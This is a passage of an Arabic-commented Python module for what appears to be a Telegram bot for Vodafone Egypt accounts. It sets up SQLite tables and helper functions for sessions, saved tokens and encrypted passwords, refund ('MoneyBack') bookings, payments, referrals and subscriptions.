        # ------------------------- الأدمن -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS admins (
                telegram_id INTEGER PRIMARY KEY,
                added_by    INTEGER,
                added_at    TEXT
            )
        """)

        # ------------------------- مستويات الصلاحيات -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS levels_control (
                telegram_id INTEGER PRIMARY KEY,
                level       TEXT DEFAULT 'user',
                note        TEXT DEFAULT '',
                updated_at  TEXT
            )
        """)

        # ------------------------- خصومات مجدولة -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS scheduled_discounts (
                telegram_id    INTEGER,
                phone          TEXT,
                offer_json     TEXT,
                scheduled_time TEXT,
                status         TEXT DEFAULT 'pending',
                created_at     TEXT,
                executed_at    TEXT,
                result         TEXT DEFAULT '',
                PRIMARY KEY (telegram_id, phone)
            )
        """)

        # ------------------------- خصومات مثبّتة (أرقام المالك) -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS fixed_discounts (
                phone           TEXT PRIMARY KEY,
                password_enc    TEXT,
                is_active       INTEGER DEFAULT 1,
                execution_count INTEGER DEFAULT 0,
                max_executions  INTEGER DEFAULT 2,
                added_at        TEXT,
                last_run        TEXT,
                last_result     TEXT DEFAULT ''
            )
        """)

        # ------------------------- إعدادات البوت -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS bot_settings (
                key   TEXT PRIMARY KEY,
                value TEXT
            )
        """)

        # ------------------------- إدارة الواجهة الديناميكية -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS ui_settings (
                item_key TEXT PRIMARY KEY,
                mode     TEXT DEFAULT 'on',
                label    TEXT DEFAULT '',
                updated_at TEXT
            )
        """)

        # ------------------------- طلبات الدفع (فودافون كاش) -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS payment_requests (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                amount      TEXT,
                sender      TEXT,
                method      TEXT DEFAULT 'vodafone_cash',
                status      TEXT DEFAULT 'pending',
                created_at  TEXT,
                reviewed_at TEXT,
                reviewed_by INTEGER,
                note        TEXT DEFAULT ''
            )
        """)

        # ------------------------- سجل النشاط -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS activity_log (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                telegram_id INTEGER,
                action      TEXT,
                details     TEXT,
                created_at  TEXT
            )
        """)

        # ------------------------- بث -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS broadcast_history (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                admin_id    INTEGER,
                message     TEXT,
                sent_ok     INTEGER DEFAULT 0,
                sent_fail   INTEGER DEFAULT 0,
                created_at  TEXT
            )
        """)

        # ------------------------- نظام الإحالة -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS referrals (
                referred_id  INTEGER PRIMARY KEY,
                referrer_id  INTEGER,
                created_at   TEXT,
                rewarded     INTEGER DEFAULT 0,
                rewarded_at  TEXT
            )
        """)

        # ------------------------- MoneyBack (طلبات + حجوزات + تدقيق) -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS moneyback_requests (
                user_id        INTEGER NOT NULL,
                request_key    TEXT NOT NULL,
                msisdn         TEXT DEFAULT '',
                enc_product_id TEXT DEFAULT '',
                description    TEXT DEFAULT '',
                amount         REAL,
                event_date     TEXT DEFAULT '',
                source         TEXT DEFAULT '',
                status         TEXT DEFAULT 'PENDING',
                refundable     INTEGER DEFAULT 0,
                is_transfer    INTEGER DEFAULT 0,
                window_deadline TEXT DEFAULT '',
                vodafone_state TEXT DEFAULT '',
                last_seen      TEXT,
                created_at     TEXT,
                updated_at     TEXT,
                refunded_at    TEXT,
                note           TEXT DEFAULT '',
                PRIMARY KEY (user_id, request_key)
            )
        """)

        c.execute("""
            CREATE TABLE IF NOT EXISTS moneyback_bookings (
                id              TEXT PRIMARY KEY,
                user_id         INTEGER NOT NULL,
                request_key     TEXT NOT NULL,
                msisdn          TEXT DEFAULT '',
                description     TEXT DEFAULT '',
                amount          REAL,
                scheduled_at    TEXT NOT NULL,
                status          TEXT DEFAULT 'SCHEDULED',
                idempotency_key TEXT DEFAULT '',
                created_at      TEXT,
                updated_at      TEXT,
                executed_at     TEXT,
                note            TEXT DEFAULT ''
            )
        """)

        c.execute("""
            CREATE TABLE IF NOT EXISTS moneyback_audit (
                id              INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id         INTEGER,
                action          TEXT,
                request_key     TEXT DEFAULT '',
                booking_id      TEXT DEFAULT '',
                status          TEXT DEFAULT '',
                detail          TEXT DEFAULT '',
                idempotency_key TEXT DEFAULT '',
                created_at      TEXT
            )
        """)

        # سجل الاسترجاعات الفعلية: مصدره حركة فودافون (C-...-REFUND) + نجاحات البوت.
        # منه بنحسب قفل الـ30 يوم وبنعرض آخر باقة اترجعت.
        c.execute("""
            CREATE TABLE IF NOT EXISTS moneyback_refund_history (
                user_id      INTEGER NOT NULL,
                refund_key   TEXT NOT NULL,
                msisdn       TEXT DEFAULT '',
                description  TEXT DEFAULT '',
                amount       REAL,
                refunded_at  TEXT DEFAULT '',
                name_char    TEXT DEFAULT '',
                source       TEXT DEFAULT '',
                created_at   TEXT,
                PRIMARY KEY (user_id, refund_key)
            )
        """)

        # ------------------------- فهارس للأداء -------------------------
        # ترقية قواعد البيانات القديمة: إضافة أي أعمدة ناقصة بأمان.
        def _ensure_column(table: str, column: str, decl: str) -> None:
            existing = {row[1] for row in c.execute(f"PRAGMA table_info({table})").fetchall()}
            if existing and column not in existing:
                c.execute(f"ALTER TABLE {table} ADD COLUMN {column} {decl}")

        # قواعد البيانات القديمة قد تكون أنشئت بجداول ناقصة بعض الأعمدة،
        # و CREATE TABLE IF NOT EXISTS لا يضيف الأعمدة الجديدة تلقائياً.
        _legacy_columns = {
            "users": [
                ("phone", "TEXT"), ("access_token", "TEXT"), ("token_expiry", "TEXT"),
                ("account_name", "TEXT DEFAULT ''"), ("current_number", "TEXT DEFAULT ''"),
                ("updated_at", "TEXT"),
            ],
            "saved_numbers": [
                ("account_name", "TEXT DEFAULT ''"), ("added_at", "TEXT"),
            ],
            "saved_tokens": [
                ("token", "TEXT"), ("expiry", "TEXT"),
                ("refresh_token", "TEXT DEFAULT ''"), ("source", "TEXT DEFAULT 'mobile'"),
            ],
            "saved_passwords": [
                ("password_encrypted", "TEXT"), ("expiry", "TEXT"),
            ],
            "subscriptions": [
                ("expiry", "TEXT"), ("status", "TEXT DEFAULT 'active'"),
                ("remaining_seconds", "INTEGER DEFAULT 0"), ("plan", "TEXT DEFAULT 'paid'"),
                ("started_at", "TEXT"), ("updated_at", "TEXT"),
            ],
            "trial_users": [
                ("started_at", "TEXT"), ("expiry", "TEXT"), ("used", "INTEGER DEFAULT 1"),
                ("note", "TEXT DEFAULT ''"),
            ],
            "banned_users": [("reason", "TEXT DEFAULT ''"), ("banned_at", "TEXT")],
            "admins": [("added_by", "INTEGER"), ("added_at", "TEXT")],
            "levels_control": [
                ("level", "TEXT DEFAULT 'user'"), ("note", "TEXT DEFAULT ''"), ("updated_at", "TEXT"),
            ],
            "scheduled_discounts": [
                ("offer_json", "TEXT"), ("scheduled_time", "TEXT"), ("status", "TEXT DEFAULT 'pending'"),
                ("created_at", "TEXT"), ("executed_at", "TEXT"), ("result", "TEXT DEFAULT ''"),
            ],
            "fixed_discounts": [
                ("password_enc", "TEXT"), ("is_active", "INTEGER DEFAULT 1"),
                ("execution_count", "INTEGER DEFAULT 0"), ("max_executions", "INTEGER DEFAULT 2"),
                ("added_at", "TEXT"), ("last_run", "TEXT"), ("last_result", "TEXT DEFAULT ''"),
            ],
            "ui_settings": [
                ("mode", "TEXT DEFAULT 'on'"), ("label", "TEXT DEFAULT ''"), ("updated_at", "TEXT"),
            ],
            "payment_requests": [
                ("amount", "TEXT"), ("sender", "TEXT"), ("method", "TEXT DEFAULT 'vodafone_cash'"),
                ("status", "TEXT DEFAULT 'pending'"), ("created_at", "TEXT"),
                ("reviewed_at", "TEXT"), ("reviewed_by", "INTEGER"), ("note", "TEXT DEFAULT ''"),
            ],
            "activity_log": [("action", "TEXT"), ("details", "TEXT"), ("created_at", "TEXT")],
            "broadcast_history": [
                ("admin_id", "INTEGER"), ("message", "TEXT"), ("sent_ok", "INTEGER DEFAULT 0"),
                ("sent_fail", "INTEGER DEFAULT 0"), ("created_at", "TEXT"),
            ],
            "referrals": [
                ("referrer_id", "INTEGER"), ("created_at", "TEXT"),
                ("rewarded", "INTEGER DEFAULT 0"), ("rewarded_at", "TEXT"),
            ],
            "moneyback_requests": [
                ("is_transfer", "INTEGER DEFAULT 0"), ("window_deadline", "TEXT DEFAULT ''"),
                ("operation_key", "TEXT DEFAULT ''"),
            ],
            "moneyback_bookings": [
                ("user_id", "INTEGER"), ("request_key", "TEXT"), ("msisdn", "TEXT DEFAULT ''"),
                ("description", "TEXT DEFAULT ''"), ("amount", "REAL"), ("scheduled_at", "TEXT"),
                ("status", "TEXT DEFAULT 'SCHEDULED'"), ("idempotency_key", "TEXT DEFAULT ''"),
                ("created_at", "TEXT"), ("updated_at", "TEXT"), ("executed_at", "TEXT"),
                ("note", "TEXT DEFAULT ''"),
            ],
            "moneyback_audit": [
                ("user_id", "INTEGER"), ("action", "TEXT"), ("request_key", "TEXT DEFAULT ''"),
                ("booking_id", "TEXT DEFAULT ''"), ("status", "TEXT DEFAULT ''"),
                ("detail", "TEXT DEFAULT ''"), ("idempotency_key", "TEXT DEFAULT ''"),
                ("created_at", "TEXT"),
            ],
            "moneyback_refund_history": [
                ("msisdn", "TEXT DEFAULT ''"), ("description", "TEXT DEFAULT ''"),
                ("amount", "REAL"), ("refunded_at", "TEXT DEFAULT ''"),
                ("name_char", "TEXT DEFAULT ''"), ("source", "TEXT DEFAULT ''"),
                ("created_at", "TEXT"),
            ],
            "bot_settings": [("value", "TEXT")],
        }
        for _tbl, _cols in _legacy_columns.items():
            for _col, _decl in _cols:
                _ensure_column(_tbl, _col, _decl)

        # ضمان وجود قيد فريد على الأرقام القديمة عشان ON CONFLICT يشتغل صح.
        for _tbl, _key_cols in (
            ("saved_numbers", "telegram_id, number"),
            ("saved_tokens", "user_id, number"),
            ("saved_passwords", "telegram_id, number"),
        ):
            try:
                _cols_sql = ", ".join(_key_cols.split(", "))
                c.execute(
                    f"DELETE FROM {_tbl} WHERE rowid NOT IN "
                    f"(SELECT MIN(rowid) FROM {_tbl} GROUP BY {_cols_sql})"
                )
                _idx_name = f"idx_{_tbl}_unique_pair"
                c.execute(
                    f"CREATE UNIQUE INDEX IF NOT EXISTS {_idx_name} ON {_tbl}({_cols_sql})"
                )
            except Exception:
                pass

        # ضبط وقت الإضافة للصفوف القديمة التي كان عمود added_at فيها غير موجود.
        c.execute(
            "UPDATE saved_numbers SET added_at = ? WHERE added_at IS NULL OR added_at = ''",
            (now_cairo().isoformat(),),
        )

        c.execute("CREATE INDEX IF NOT EXISTS idx_saved_numbers_user ON saved_numbers(telegram_id)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_mb_requests_user ON moneyback_requests(user_id, status)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_mb_requests_operation ON moneyback_requests(user_id, operation_key)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_mb_bookings_due ON moneyback_bookings(status, scheduled_at)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_mb_bookings_user ON moneyback_bookings(user_id, status)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_mb_audit_user ON moneyback_audit(user_id, created_at)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_mb_refunds_user ON moneyback_refund_history(user_id, refunded_at)")
        # حجز نشط واحد فقط لنفس الطلب: يمنع الحجز المكرر حتى لو المستخدم داس مرتين.
        c.execute(
            "CREATE UNIQUE INDEX IF NOT EXISTS idx_mb_booking_active "
            "ON moneyback_bookings(user_id, request_key) "
            "WHERE status IN ('SCHEDULED', 'EXECUTING')"
        )
        c.execute("CREATE INDEX IF NOT EXISTS idx_tokens_user ON saved_tokens(user_id)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_activity_user ON activity_log(telegram_id)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_referrals_referrer ON referrals(referrer_id)")

        # ------------------------- بذور الإعدادات -------------------------
        for key, value in DEFAULT_BOT_SETTINGS.items():
            c.execute("INSERT OR IGNORE INTO bot_settings (key, value) VALUES (?, ?)", (key, value))
        c.execute(
            "INSERT OR IGNORE INTO admins (telegram_id, added_by, added_at) VALUES (?, ?, ?)",
            (OWNER_ID, OWNER_ID, now_cairo().isoformat()),
        )
        c.execute(
            "INSERT OR IGNORE INTO levels_control (telegram_id, level, note, updated_at) VALUES (?, 'owner', 'المالك', ?)",
            (OWNER_ID, now_cairo().isoformat()),
        )
        conn.commit()


try:
    init_db()
except Exception as exc:  # noqa: BLE001
    logger.critical("❌ فشل تهيئة قاعدة البيانات %s: %s", DB_PATH, exc)
    raise SystemExit(3) from exc

try:
    migrate_legacy_passwords()
except Exception as exc:  # noqa: BLE001
    logger.warning("[CRYPTO] legacy migration failed: %s", exc)


# ==============================================================================
#  إعدادات البوت (key/value)
# ==============================================================================
# ==============================================================================
#  مدير اتصالات SQLite وكاش ذكي لإعدادات البوت والواجهة
# ==============================================================================
class _DBSession:
    """مدير سياق يضمن commit/rollback وإغلاق الاتصال فعلياً لمنع تسريب الملفات."""

    def __enter__(self) -> sqlite3.Connection:
        self.conn = get_db_connection()
        return self.conn

    def __exit__(self, exc_type: Any, exc_val: Any, exc_tb: Any) -> None:
        try:
            if exc_type is None:
                self.conn.commit()
            else:
                self.conn.rollback()
        finally:
            self.conn.close()


_SETTINGS_CACHE: Dict[str, Tuple[float, Optional[str]]] = {}
_UI_CACHE: Dict[str, Tuple[float, str, str]] = {}
_DB_CACHE_TTL = 5.0  # كاش سريع 5 ثواني يقلل ضغط القراءة ويظل محدثاً دائماً


def get_setting(key: str, default: str = "") -> str:
    now_ts = time.monotonic()
    cached = _SETTINGS_CACHE.get(key)
    if cached and (now_ts - cached[0]) < _DB_CACHE_TTL:
        return cached[1] if cached[1] is not None else default

    with _DBSession() as conn:
        row = conn.execute("SELECT value FROM bot_settings WHERE key = ?", (key,)).fetchone()
    val = row["value"] if row else None
    _SETTINGS_CACHE[key] = (now_ts, val)
    return val if val is not None else default


def set_setting(key: str, value: str) -> None:
    str_val = str(value)
    with _DBSession() as conn:
        conn.execute(
            "INSERT OR REPLACE INTO bot_settings (key, value) VALUES (?, ?)", (key, str_val)
        )
    _SETTINGS_CACHE[key] = (time.monotonic(), str_val)


def get_int_setting(key: str, default: int = 0) -> int:
    try:
        return int(get_setting(key, str(default)))
    except Exception:
        return default


def get_bool_setting(key: str, default: bool = False) -> bool:
    return get_setting(key, "1" if default else "0") == "1"


def get_json_setting(key: str, default: Any = None) -> Any:
    raw = get_setting(key, "")
    if not raw:
        return default
    try:
        return json.loads(raw)
    except Exception:
        return default


def set_json_setting(key: str, value: Any) -> None:
    set_setting(key, json.dumps(value, ensure_ascii=False))


# ==============================================================================
#  إدارة الواجهة الديناميكية (Dynamic UI Manager)
# ==============================================================================
UI_MODE_ON = "on"          # ظاهر وشغّال
UI_MODE_OFF = "off"        # مخفي (بيتشال من القائمة)
UI_MODE_SOON = "soon"      # ظاهر لكن "قريباً" ومقفول


def _get_ui_row(item_key: str) -> Tuple[str, str]:
    now_ts = time.monotonic()
    cached = _UI_CACHE.get(item_key)
    if cached and (now_ts - cached[0]) < _DB_CACHE_TTL:
        return cached[1], cached[2]

    with _DBSession() as conn:
        row = conn.execute(
            "SELECT mode, label FROM ui_settings WHERE item_key = ?", (item_key,)
        ).fetchone()
    mode = row["mode"] if row and row["mode"] else UI_MODE_ON
    label = row["label"] if row and row["label"] else ""
    _UI_CACHE[item_key] = (now_ts, mode, label)
    return mode, label


def set_ui_mode(item_key: str, mode: str, label: str = "") -> None:
    with _DBSession() as conn:
        conn.execute(
            """INSERT OR REPLACE INTO ui_settings (item_key, mode, label, updated_at)
               VALUES (?, ?, ?, ?)""",
            (item_key, mode, label, now_cairo().isoformat()),
        )
    _UI_CACHE[item_key] = (time.monotonic(), mode, label)


def get_ui_mode(item_key: str) -> str:
    mode, _ = _get_ui_row(item_key)
    return mode


def get_ui_label(item_key: str, default_label: str) -> str:
    _, label = _get_ui_row(item_key)
    return label or default_label


def is_ui_enabled(item_key: str) -> bool:
    return get_ui_mode(item_key) != UI_MODE_OFF


def list_ui_overrides() -> List[Dict[str, str]]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT * FROM ui_settings ORDER BY item_key").fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  إدارة المستخدمين
# ==============================================================================
def save_user(
    telegram_id: int,
    phone: str,
    token: str,
    expiry: datetime,
    account_name: str = "",
    *,
    refresh_token: str = "",
    source: str = "mobile",
) -> None:
    """حفظ الجلسة والتوكن والرقم وتعيينه كحساب نشط في عملية ذرية واحدة (Atomic Transaction)."""
    clean_name = (account_name or "").strip()
    if not clean_name or clean_name in ("بطل", "VF-app", "صديقي"):
        jwt_name = extract_name_from_jwt(token, "")
        clean_name = jwt_name if jwt_name not in ("", "صديقي", "بطل") else (
            get_saved_account_name(telegram_id, phone) or "صديقي"
        )

    now_iso = now_cairo().isoformat()
    exp_iso = expiry.isoformat()
    with _DBSession() as conn:
        conn.execute(
            """INSERT OR REPLACE INTO users
               (telegram_id, phone, access_token, token_expiry, account_name, current_number, updated_at)
               VALUES (?, ?, ?, ?, ?, ?, ?)""",
            (telegram_id, phone, token, exp_iso, clean_name, phone, now_iso),
        )
        conn.execute(
            """INSERT INTO saved_tokens (user_id, number, token, expiry, refresh_token, source)
               VALUES (?, ?, ?, ?, ?, ?)
               ON CONFLICT(user_id, number) DO UPDATE SET
                   token = excluded.token,
                   expiry = excluded.expiry,
                   refresh_token = CASE
                       WHEN excluded.refresh_token != '' THEN excluded.refresh_token
                       ELSE saved_tokens.refresh_token
                   END,
                   source = CASE
                       WHEN excluded.refresh_token != '' THEN excluded.source
                       ELSE saved_tokens.source
                   END""",
            (telegram_id, phone, token, exp_iso, refresh_token or "", source or "mobile"),
        )
        conn.execute(
            """INSERT INTO saved_numbers (telegram_id, number, account_name, added_at)
               VALUES (?, ?, ?, ?)
               ON CONFLICT(telegram_id, number) DO UPDATE SET
                   account_name = CASE
                       WHEN excluded.account_name NOT IN ('', 'صديقي', 'بطل', 'VF-app')
                           THEN excluded.account_name
                       ELSE saved_numbers.account_name
                   END""",
            (telegram_id, phone, clean_name, now_iso),
        )


def _active_number(telegram_id: int) -> str:
    """رقم الحساب النشط حالياً للمستخدم (أو سلسلة فاضية لو مش مسجل دخول)."""
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT phone, current_number FROM users WHERE telegram_id = ?",
            (telegram_id,),
        ).fetchone()
    if not row:
        return ""
    return str(row["current_number"] or row["phone"] or "").strip()


def get_user(telegram_id: int) -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT phone, access_token, token_expiry, account_name, current_number FROM users WHERE telegram_id = ?",
            (telegram_id,),
        ).fetchone()
        if not row:
            return None
        active_number = str(row["current_number"] or row["phone"] or "").strip()
        token, expiry_raw, acc_name = row["access_token"], row["token_expiry"], row["account_name"]
        # لو الرقم النشط مختلف عن آخر رقم اتسجل، نجيب توكنه من جدول التوكنات
        if active_number and active_number != row["phone"]:
            trow = conn.execute(
                "SELECT token, expiry FROM saved_tokens WHERE user_id = ? AND number = ?",
                (telegram_id, active_number),
            ).fetchone()
            if trow and trow["token"]:
                token, expiry_raw = trow["token"], trow["expiry"]
            else:
                # ممنوع نستخدم توكن حساب تاني بالغلط
                token = ""
                expiry_raw = (now_cairo() - timedelta(seconds=1)).isoformat()
            nrow = conn.execute(
                "SELECT account_name FROM saved_numbers WHERE telegram_id = ? AND number = ?",
                (telegram_id, active_number),
            ).fetchone()
            if nrow and nrow["account_name"]:
                acc_name = nrow["account_name"]
    try:
        expiry = datetime.fromisoformat(expiry_raw)
    except Exception:
        expiry = now_cairo() - timedelta(seconds=1)

    acc_name = (acc_name or "").strip()
    if not acc_name or acc_name in ("بطل", "VF-app", "صديقي"):
        acc_name = extract_name_from_jwt(token or "", "صديقي")

    return {
        "phone": active_number or row["phone"],
        "access_token": token,
        "token_expiry": expiry,
        "account_name": acc_name,
        "current_number": active_number or row["phone"],
    }


def delete_user(telegram_id: int) -> None:
    with _DBSession() as conn:
        conn.execute("DELETE FROM users WHERE telegram_id = ?", (telegram_id,))


def set_current_number(telegram_id: int, phone: str) -> None:
    """تبديل الحساب النشط ذرياً مع تحميل توكنه واسمه من قاعدة البيانات."""
    with _DBSession() as conn:
        trow = conn.execute(
            "SELECT token, expiry FROM saved_tokens WHERE user_id = ? AND number = ?",
            (telegram_id, phone),
        ).fetchone()
        nrow = conn.execute(
            "SELECT account_name FROM saved_numbers WHERE telegram_id = ? AND number = ?",
            (telegram_id, phone),
        ).fetchone()
        name = (nrow["account_name"] if nrow and nrow["account_name"] else "")
        if trow and trow["token"]:
            if not name:
                name = extract_name_from_jwt(trow["token"], "صديقي")
            conn.execute(
                """UPDATE users SET phone = ?, current_number = ?, access_token = ?,
                          token_expiry = ?, account_name = ?, updated_at = ?
                   WHERE telegram_id = ?""",
                (phone, phone, trow["token"], trow["expiry"], name, now_cairo().isoformat(), telegram_id),
            )
        else:
            # مفيش توكن محفوظ للرقم ده: نفضّي التوكن القديم عشان مايتستخدمش بالغلط لحساب تاني
            conn.execute(
                """UPDATE users SET phone = ?, current_number = ?, access_token = '',
                          token_expiry = ?, account_name = ?, updated_at = ?
                   WHERE telegram_id = ?""",
                (phone, phone, (now_cairo() - timedelta(seconds=1)).isoformat(), name, now_cairo().isoformat(), telegram_id),
            )


# ==============================================================================
#  الأرقام المحفوظة
# ==============================================================================
def save_number(telegram_id: int, number: str, account_name: str = "") -> None:
    clean_name = (account_name or "").strip()
    with _DBSession() as conn:
        conn.execute(
            """INSERT INTO saved_numbers (telegram_id, number, account_name, added_at)
               VALUES (?, ?, ?, ?)
               ON CONFLICT(telegram_id, number) DO UPDATE SET
                   account_name = CASE
                       WHEN excluded.account_name NOT IN ('', 'صديقي', 'بطل', 'VF-app')
                           THEN excluded.account_name
                       ELSE saved_numbers.account_name
                   END""",
            (telegram_id, number, clean_name, now_cairo().isoformat()),
        )


def get_saved_numbers(telegram_id: int) -> List[str]:
    with _DBSession() as conn:
        rows = conn.execute(
            "SELECT number FROM saved_numbers WHERE telegram_id = ? ORDER BY added_at", (telegram_id,)
        ).fetchall()
    return [r["number"] for r in rows]


def get_saved_account_name(telegram_id: int, number: str) -> str:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT account_name FROM saved_numbers WHERE telegram_id = ? AND number = ?",
            (telegram_id, number),
        ).fetchone()
    return row["account_name"] if row and row["account_name"] else ""


def delete_saved_number(telegram_id: int, number: str) -> None:
    """حذف الرقم وتوكنه وكلمة مروره في معاملة واحدة."""
    with _DBSession() as conn:
        conn.execute(
            "DELETE FROM saved_numbers WHERE telegram_id = ? AND number = ?", (telegram_id, number)
        )
        conn.execute(
            "DELETE FROM saved_passwords WHERE telegram_id = ? AND number = ?", (telegram_id, number)
        )
        conn.execute(
            "DELETE FROM saved_tokens WHERE user_id = ? AND number = ?", (telegram_id, number)
        )


# ==============================================================================
#  التوكنات
# ==============================================================================
def save_token(
    user_id: int,
    number: str,
    token: str,
    expiry: datetime,
    *,
    refresh_token: str = "",
    source: str = "mobile",
) -> None:
    with _DBSession() as conn:
        conn.execute(
            """INSERT INTO saved_tokens (user_id, number, token, expiry, refresh_token, source)
               VALUES (?, ?, ?, ?, ?, ?)
               ON CONFLICT(user_id, number) DO UPDATE SET
                   token = excluded.token,
                   expiry = excluded.expiry,
                   refresh_token = CASE
                       WHEN excluded.refresh_token != '' THEN excluded.refresh_token
                       ELSE saved_tokens.refresh_token
                   END,
                   source = CASE
                       WHEN excluded.refresh_token != '' THEN excluded.source
                       ELSE saved_tokens.source
                   END""",
            (user_id, number, token, expiry.isoformat(), refresh_token or "", source or "mobile"),
        )


def get_saved_refresh_token(user_id: int, number: str) -> Optional[Dict[str, str]]:
    """يرجّع refresh_token المحفوظ ومصدره (mobile/web) لو موجود."""
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT refresh_token, source FROM saved_tokens WHERE user_id = ? AND number = ?",
            (user_id, number),
        ).fetchone()
    if not row or not (row["refresh_token"] or "").strip():
        return None
    return {
        "refresh_token": str(row["refresh_token"]).strip(),
        "source": str(row["source"] or "mobile"),
    }


def get_valid_token(user_id: int, number: str) -> Optional[str]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT token, expiry FROM saved_tokens WHERE user_id = ? AND number = ?",
            (user_id, number),
        ).fetchone()
    if row:
        try:
            if datetime.fromisoformat(row["expiry"]) > now_cairo():
                return row["token"]
        except Exception:
            pass
    return None


def get_token_expiry(user_id: int, number: str) -> Optional[datetime]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT expiry FROM saved_tokens WHERE user_id = ? AND number = ?",
            (user_id, number),
        ).fetchone()
    if row:
        try:
            return datetime.fromisoformat(row["expiry"])
        except Exception:
            return None
    return None


def delete_saved_token(user_id: int, number: str) -> None:
    with _DBSession() as conn:
        conn.execute(
            "DELETE FROM saved_tokens WHERE user_id = ? AND number = ?", (user_id, number)
        )


# ==============================================================================
#  كلمات المرور المشفّرة (72 ساعة)
# ==============================================================================
def save_password(user_id: int, number: str, password: str, expiry_hours: int = PASSWORD_TTL_HOURS) -> None:
    expiry = now_cairo() + timedelta(hours=expiry_hours)
    with _DBSession() as conn:
        conn.execute(
            """INSERT OR REPLACE INTO saved_passwords
               (telegram_id, number, password_encrypted, expiry) VALUES (?, ?, ?, ?)""",
            (user_id, number, encrypt_password(password), expiry.isoformat()),
        )


def get_saved_password(user_id: int, number: str) -> Optional[str]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT password_encrypted, expiry FROM saved_passwords WHERE telegram_id = ? AND number = ?",
            (user_id, number),
        ).fetchone()
    if not row:
        return None
    try:
        if datetime.fromisoformat(row["expiry"]) > now_cairo():
            pw = decrypt_password(row["password_encrypted"])
            return pw if pw else None
    except Exception:
        delete_saved_password(user_id, number)
    return None


def delete_saved_password(user_id: int, number: str) -> None:
    with _DBSession() as conn:
        conn.execute(
            "DELETE FROM saved_passwords WHERE telegram_id = ? AND number = ?", (user_id, number)
        )


def purge_expired_passwords() -> int:
    with _DBSession() as conn:
        cur = conn.execute(
            "DELETE FROM saved_passwords WHERE expiry <= ?", (now_cairo().isoformat(),)
        )
        return cur.rowcount


# ==============================================================================
#  الاشتراكات
# ==============================================================================
def is_free_mode() -> bool:
    return get_setting("free_mode", "1") == "1"


def set_free_mode(enabled: bool) -> None:
    set_setting("free_mode", "1" if enabled else "0")


def get_subscription(telegram_id: int) -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT * FROM subscriptions WHERE telegram_id = ?", (telegram_id,)
        ).fetchone()
    return dict(row) if row else None


def get_subscription_expiry(telegram_id: int) -> Optional[datetime]:
    sub = get_subscription(telegram_id)
    if not sub or not sub.get("expiry"):
        return None
    try:
        return datetime.fromisoformat(sub["expiry"])
    except Exception:
        return None


def is_subscription_active(telegram_id: int) -> bool:
    sub = get_subscription(telegram_id)
    if not sub or sub.get("status") != "active" or not sub.get("expiry"):
        return False
    try:
        return datetime.fromisoformat(sub["expiry"]) > now_cairo()
    except Exception:
        return False


def add_subscription(telegram_id: int, days: int = 0, hours: int = 0, plan: str = "paid") -> datetime:
    """إضافة اشتراك (أيام/ساعات) فوق المتبقي إن وجد مع الحفاظ على تاريخ البداية الأصلي."""
    now = now_cairo()
    current = get_subscription_expiry(telegram_id)
    base = current if current and current > now else now
    new_expiry = base + timedelta(days=days, hours=hours)
    now_iso = now.isoformat()
    with _DBSession() as conn:
        conn.execute(
            """INSERT INTO subscriptions
               (telegram_id, expiry, status, remaining_seconds, plan, started_at, updated_at)
               VALUES (?, ?, 'active', 0, ?, ?, ?)
               ON CONFLICT(telegram_id) DO UPDATE SET
                   expiry = excluded.expiry,
                   status = 'active',
                   remaining_seconds = 0,
                   plan = excluded.plan,
                   updated_at = excluded.updated_at""",
            (telegram_id, new_expiry.isoformat(), plan, now_iso, now_iso),
        )
    return new_expiry


def pause_subscription(telegram_id: int) -> bool:
    """إيقاف مؤقت مع حفظ الثواني المتبقية."""
    now = now_cairo()
    expiry = get_subscription_expiry(telegram_id)
    if not expiry or expiry <= now:
        return False
    remaining = int((expiry - now).total_seconds())
    with _DBSession() as conn:
        cur = conn.execute(
            "UPDATE subscriptions SET status = 'paused', remaining_seconds = ?, updated_at = ? "
            "WHERE telegram_id = ? AND status = 'active'",
            (remaining, now.isoformat(), telegram_id),
        )
        return cur.rowcount > 0


def resume_subscription(telegram_id: int) -> bool:
    sub = get_subscription(telegram_id)
    if not sub or sub.get("status") != "paused":
        return False
    now = now_cairo()
    remaining = int(sub.get("remaining_seconds") or 0)
    new_expiry = now + timedelta(seconds=max(remaining, 0))
    with _DBSession() as conn:
        conn.execute(
            "UPDATE subscriptions SET status = 'active', expiry = ?, remaining_seconds = 0, updated_at = ? WHERE telegram_id = ?",
            (new_expiry.isoformat(), now.isoformat(), telegram_id),
        )
    return True


def remove_subscription(telegram_id: int) -> bool:
    with _DBSession() as conn:
        cur = conn.execute("DELETE FROM subscriptions WHERE telegram_id = ?", (telegram_id,))
        return cur.rowcount > 0


def list_subscriptions(active_only: bool = False) -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        if active_only:
            rows = conn.execute(
